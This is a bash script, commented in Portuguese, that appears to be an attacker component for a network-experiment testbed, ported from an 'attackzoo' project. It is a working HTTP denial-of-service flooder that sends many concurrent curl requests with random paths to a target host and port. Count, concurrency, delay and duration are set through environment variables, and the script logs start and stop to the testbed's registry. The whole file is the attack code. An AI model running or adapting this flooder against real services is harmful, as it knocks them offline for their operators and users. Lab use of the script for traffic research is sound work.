#!/usr/bin/env bash
# web-dos.sh - DoS HTTP simples (porte de attackzoo/docker/attackers/dos-http-simple).
#
# Diferenças em relação ao attackzoo:
#   - O alvo NÃO é mais um IP posicional fixo. Ele é resolvido pelo node-actor
#     do mentored: o /entry.sh anexa $SERVER_NA_NAME como ultimo argumento (quando
#     ADD_SERVER_IP_TO_COMMAND != no) e esse nome resolve via /etc/hosts.
#   - A porta e a intensidade vêm de variáveis de ambiente (declaradas no YAML
#     do experimento), e não de argumentos posicionais.
#   - Marcamos início/fim no registry do mentored e gravamos em /app/results.
set -x

INAME="${INAME:-net1}"

# Resolução do alvo (mesma convenção do generic-client/random-requests.sh):
#   1) NA_TARGET (regex de node-actor) -> mentored-get-ip
#   2) 1o argumento posicional (o nome anexado pelo entry.sh)
#   3) SERVER_NA_NAME diretamente
if [ -n "$NA_TARGET" ]; then
    TARGET=$(mentored-get-ip --na-regex "$NA_TARGET" --iname "$INAME")
elif [ -n "$1" ]; then
    TARGET="$1"
else
    TARGET="$SERVER_NA_NAME"
fi

PORT="${TARGET_PORT:-80}"
COUNT="${COUNT:-200}"
CONCURRENCY="${CONCURRENCY:-50}"
DELAY_MS="${DELAY_MS:-100}"
DURATION_S="${DURATION_S:-0}"
PAYLOAD_SIZE="${PAYLOAD_SIZE:-16}"
RESULTS_DIR="${RESULTS_DIR:-/app/results}"

mkdir -p "$RESULTS_DIR"
[ "$CONCURRENCY" -lt 1 ] && CONCURRENCY=1
[ "$PAYLOAD_SIZE" -lt 1 ] && PAYLOAD_SIZE=16

# Rastreabilidade no registry do mentored (não falha se o util não existir)
mentored-registry-action -a attack-dos-http-simple -o "$RESULTS_DIR" \
    --destination_ports "$PORT" \
    -n "Iniciando DoS HTTP em $TARGET:$PORT" 2>/dev/null || true

delay() {
    if [ "$DELAY_MS" -gt 0 ]; then
        sleep "$(printf '%d.%03d' $((DELAY_MS / 1000)) $((DELAY_MS % 1000)))"
    fi
}

DOS() {
    STR=$(tr -dc 'a-z0-9' < /dev/urandom | fold -w "$PAYLOAD_SIZE" | head -n 1)
    curl -s "http://${TARGET}:${PORT}/${STR}" -o /dev/null
}

if [ -z "$TARGET" ]; then
    echo "ERRO: alvo não resolvido (defina SERVER_NA_NAME, NA_TARGET ou passe o IP)."
    exit 1
fi

started_at="$SECONDS"
for i in $(seq 1 "$COUNT"); do
    if [ "$DURATION_S" -gt 0 ] && [ $((SECONDS - started_at)) -ge "$DURATION_S" ]; then
        break
    fi
    while [ "$(jobs -pr | wc -l)" -ge "$CONCURRENCY" ]; do
        wait -n || true
    done
    DOS &
    delay
done
while [ "$(jobs -pr | wc -l)" -gt 0 ]; do
    if [ "$DURATION_S" -gt 0 ] && [ $((SECONDS - started_at)) -ge "$DURATION_S" ]; then
        break
    fi
    wait -n || true
done

mentored-registry-action -a attack-stop-dos-http-simple -o "$RESULTS_DIR" \
    --destination_ports "$PORT" \
    -n "Encerrando DoS HTTP em $TARGET:$PORT" 2>/dev/null || true
